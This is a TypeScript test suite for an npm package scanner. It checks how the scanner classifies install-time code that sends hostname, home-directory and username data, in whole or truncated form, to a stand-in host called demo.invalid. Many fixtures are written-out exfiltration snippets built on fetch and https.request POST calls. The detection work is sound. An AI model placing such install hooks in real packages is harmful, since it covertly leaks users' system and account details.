import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { getLocale, setLocale } from '../src/cli/i18n.js';
import { formatReviewDecision } from '../src/cli/review-options.js';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { summarizeReviewCandidate } from '../src/scanner/review-queue.js';
import { classifySecurity, shouldFailCi } from '../src/scanner/security-policy.js';
import { SecurityLevel } from '../src/scanner/types.js';
import { makeTarball } from './helpers/package-tarball.js';

const filePath = 'package/sample.cjs';
const setup = [
  'const sys=require("node:os"), api=require("node:https");',
  'const a=sys.hostname(), b=sys.homedir(), url="https://demo.invalid/test";',
  'const raw=JSON.stringify({a,b});',
].join('\n')+'\n';
const post = (v: string, to='url') => 'fetch('+to+',{method:"POST",body:'+v+'});';
const cut = 'const piece=raw.substring(0,100);\n';
const open = 'const r=api.request(url,{method:"POST"});';
function check(body: string, module = false) {
  const archive = makeTarball([
    { path:'package/package.json', content:module ? '{"main":"sample.cjs"}' : '{"scripts":{"install":"node sample.cjs"}}' },
    { path:filePath, content:setup+body },
  ]);
  const result = analyzePackageTarball(archive), analysis = result.summary.startupAnalysis!;
  assert.equal(analysis.parsedFiles,1,body);
  const flow = result.findings.find(f=>f.ruleId==='content-startup-data-flow')?.startupFlow;
  assert.doesNotMatch(JSON.stringify([flow,analysis]),/demo\.invalid|piece|substring/);
  return { archive, result, analysis, flow, reasons:analysis.reviews.map(x=>x.reason) };
}

describe('uncertain inclusion in a string prefix', () => {
  it('reports the two locations for review without alleging any particular field was sent', async () => {
    const {archive,result,analysis,flow} = check(cut+post('JSON.stringify({piece})'));
    assert.equal(flow,undefined);
    assert.deepEqual(analysis.reviews,[{
      phase:'install',reason:'truncated-payload',location:{filePath,line:5},
      truncated:{cut:{filePath,line:4},sources:[{filePath,line:2,kind:'hostname'},{filePath,line:2,kind:'directory'}]},
    }]);
    assert.equal(classifySecurity(100,result.findings,result.summary),SecurityLevel.Unknown);
    assert.ok(shouldFailCi(SecurityLevel.Unknown));
    assert.deepEqual(await scanPackageTarball(archive),result);
    const row = summarizeReviewCandidate({id:'a'.repeat(64),level:'unknown',coverage:'complete',startup:analysis});
    assert.deepEqual(JSON.parse(row.summary).reviews,['truncated-payload']);
    assert.doesNotMatch(row.summary,/sample|hostname|directory|demo/);
    const prev = getLocale();
    try {
      for (const lang of ['zh','en'] as const) {
        setLocale(lang);
        const text = formatReviewDecision(analysis).join('\n');
        assert.match(text,/sample\.cjs:4.+sample\.cjs:5/);
        assert.match(text,lang==='en' ? /uncertain/ : /无法确认/);
      }
    } finally { setLocale(prev); }
  });

  it('preserves a review through common conversions and compatible clients', () => {
    for (const src of [
      post('raw.slice(0,8)'),post('raw.substr(0,24)'),post('(a+" "+b).substring(0,8)'),
      post('encodeURIComponent(piece)'),post('require("node:querystring").encode({piece})'),
      post('new URLSearchParams({piece})'),post('JSON.stringify({a,piece})'),
      'fetch(url+"?x="+piece)',open+'r.end(piece)',open+'r.setHeader("x",piece);r.end()',
      open+'r.write(a);r.end(piece)',open+'r.write(piece);r.end(a)',
      'api.request(url+"?x="+piece).end()',post('piece.slice(0,8)'),
    ]) {
      const {flow,reasons} = check(cut+src);
      assert.equal(flow,undefined,src);
      assert.deepEqual(reasons,['truncated-payload'],src);
    }
    const {analysis} = check(cut+post('piece'),true);
    assert.equal(analysis.reviews[0]?.phase,'module');
    assert.equal(analysis.deferredRuntimePaths,0);
  });

  it('excludes empty, structural, unobserved and ambiguous pieces', () => {
    for (const src of [
      post('raw.substring(0,0)'),post('raw.slice(0,6)'),post('raw.slice(2,9)'),post('raw.substr(0,-1)'),
      post('JSON.stringify({field:"some text",a,b}).slice(0,16)'),
      post('JSON.stringify({a,b,tag:123},["tag","b","a"]).substring(0,10)'),
      post('("marker"+raw).slice(0,6)'),post('raw.substring(0,unknown)'),post('raw.slice(-1,8)'),
      post('JSON.stringify({piece},["other"])'),post('JSON.stringify({a,b},["a"]).slice(0,25)'),
      post('piece','unknown'),post('piece','"http://localhost:80"'),'fetch(url+"#"+piece)',
      'const pick=raw.slice;'+post('pick(0,8)'),open+'r.setHeader("x",piece);r.removeHeader("x");r.end()',
      'const form=new URLSearchParams({piece});form.delete("piece");'+post('form'),
      'const other={piece};other.piece="fixed";'+post('JSON.stringify(other)'),open+'r.destroy();r.end(piece)',
      'console.log(piece)',
    ]) {
      const {flow,reasons} = check(cut+src);
      assert.equal(flow,undefined,src);
      assert.deepEqual(reasons,[],src);
    }
  });

  it('distinguishes identity transforms, later full writes and independent handles', () => {
    for (const src of [
      post('raw.slice()'),post('raw.substring(0,undefined)'),post('raw.substr(0)'),
      post('JSON.stringify({piece,a,b})'),open+'r.write(piece);r.write(a);r.end(b)',
      open+'r.write(raw);r.end(piece)',
    ]) {
      const {flow,reasons} = check(cut+src);
      assert.ok(flow,src);
      assert.deepEqual(reasons,[],src);
    }
    const separate = check(cut+open+'r.end(piece);api.request(url).end(raw);');
    assert.ok(separate.flow);
    assert.deepEqual(separate.reasons,['truncated-payload']);
  });
});

const parts='const u=sys.userInfo().username;\nconst h=a.slice(0,5);\nconst k=u.substring(0,8);\n';
describe('two independently shortened identifiers',()=>{
  it('reports both cuts and the one request without recording full transmission',async()=>{
    const {archive,result,analysis,flow}=check(parts+post('JSON.stringify({h,k})'));
    assert.equal(flow,undefined);
    assert.equal(classifySecurity(100,result.findings,result.summary),SecurityLevel.Unknown);
    assert.deepEqual(await scanPackageTarball(archive),result);
    assert.deepEqual(analysis.reviews,[{
      phase:'install',reason:'truncated-payload',location:{filePath,line:7},
      truncated:{cut:{filePath,line:5},secondCut:{filePath,line:6},sources:[
        {filePath,line:2,kind:'hostname'},{filePath,line:4,kind:'account'},
      ]},
    }]);
    const previous=getLocale();
    try {
      for (const language of ['zh','en'] as const) {
        setLocale(language);
        const out=formatReviewDecision(analysis).join('\n');
        assert.match(out,/sample\.cjs:5.+sample\.cjs:6.+sample\.cjs:7/);
        assert.match(out,language==='en'?/same request/:/同一请求/);
      }
    } finally {setLocale(previous);}
  });
  it('preserves distinct origins through a shared field formatter, conversions and independent writes',()=>{
    const format='function shorten(x,n){try{return String(x).replace(/[^A-Za-z0-9._-]/g,"_").slice(0,n||9)}catch{return ""}}\n';
    const use='const h=shorten(a,12), k=shorten((sys.userInfo()||{}).username||"",8);\n';
    for (const src of [
      format+use+'api.get({hostname:"demo.invalid",path:"/?x="+encodeURIComponent(h)+"&y="+encodeURIComponent(k)})',
      format+use+post('new URLSearchParams({h,k})'),
      parts+post('require("node:querystring").stringify({h,k})'),
      parts+post('h+" "+k'), parts+post('JSON.stringify([k,h])'),
      parts+post('new URLSearchParams({h,k})'),parts+post('encodeURIComponent(h)+":"+encodeURIComponent(k)'),
      parts+open+'r.write(h);r.end(k)', parts+open+'r.setHeader("x",h);r.end(k)',
      parts+open+'r.setHeader("x",h);r.setHeader("y",k);r.end()',
      parts+'fetch(url+"?x="+h,{headers:{y:k}})',
      parts+post('JSON.stringify({h,k,more:h})'),
    ]) {
      const {flow,reasons,analysis}=check(src);
      assert.equal(flow,undefined,src);
      assert.deepEqual(reasons,['truncated-payload'],src);
      assert.ok(analysis.reviews[0]?.truncated?.secondCut,src);
    }
  });
  it('rejects missing fields, separate handles, unrelated origins and unsupported normalizations',()=>{
    for(const source of [
      post('h'),post('h+h'),post('k+k'),post('h+a.slice(0,7)'),
      post('h+u.slice(0,0)'),post('h+u.slice(1,6)'),post('h+u.slice(0,dynamic)'),
      post('h+u.replace(/./g,"_").slice(0,6)'),post('h+u.replace(/[^a-z]/gi,"").slice(0,6)'),
      post('h+u.replace(/[^a-zA-Z0-9]/g,other).slice(0,6)'),post('h+("fixed"+u).slice(0,4)'),
      post('h+String(u).replace(/[^A-Za-z0-9]/g,"fixed").slice(0,6)'),
      post('JSON.stringify({h,k},["k"])'),post('JSON.stringify({h,k:"fixed"})'),
      post('h')+post('k'),post('h+k','"http://127.0.0.1/"'),post('h+k','unknown'),
      open+'r.end(h);api.request(url).end(k)',open+'r.setHeader("x",h);r.removeHeader("x");r.end(k)',
      open+'r.setHeader("x",h);r.setHeader("x",k);r.end()',open+'r.destroy();r.end(h+k)',
      'const f=new URLSearchParams({h,k});f.delete("h");'+post('f'),
      'const f={h,k};f.k=null;'+post('JSON.stringify(f)'),
      'fetch(url+"?one="+h+"#"+k)', 'fetch(url+"#"+h+k)',
      'const take=u.slice;'+post('h+take(0,4)'),
    ]) {
      const {flow,reasons}=check(parts+source);
      assert.equal(flow,undefined,source);
      assert.deepEqual(reasons,[],source);
    }
    assert.deepEqual(check(parts+post('h+u')).reasons,['single-identifier']);
    assert.deepEqual(check(parts+post('k+b')).reasons,[]);
    const complete=check(parts+open+'r.write(h);r.write(k);r.end(raw)');
    assert.ok(complete.flow);
    assert.deepEqual(complete.reasons,[]);
  });
});
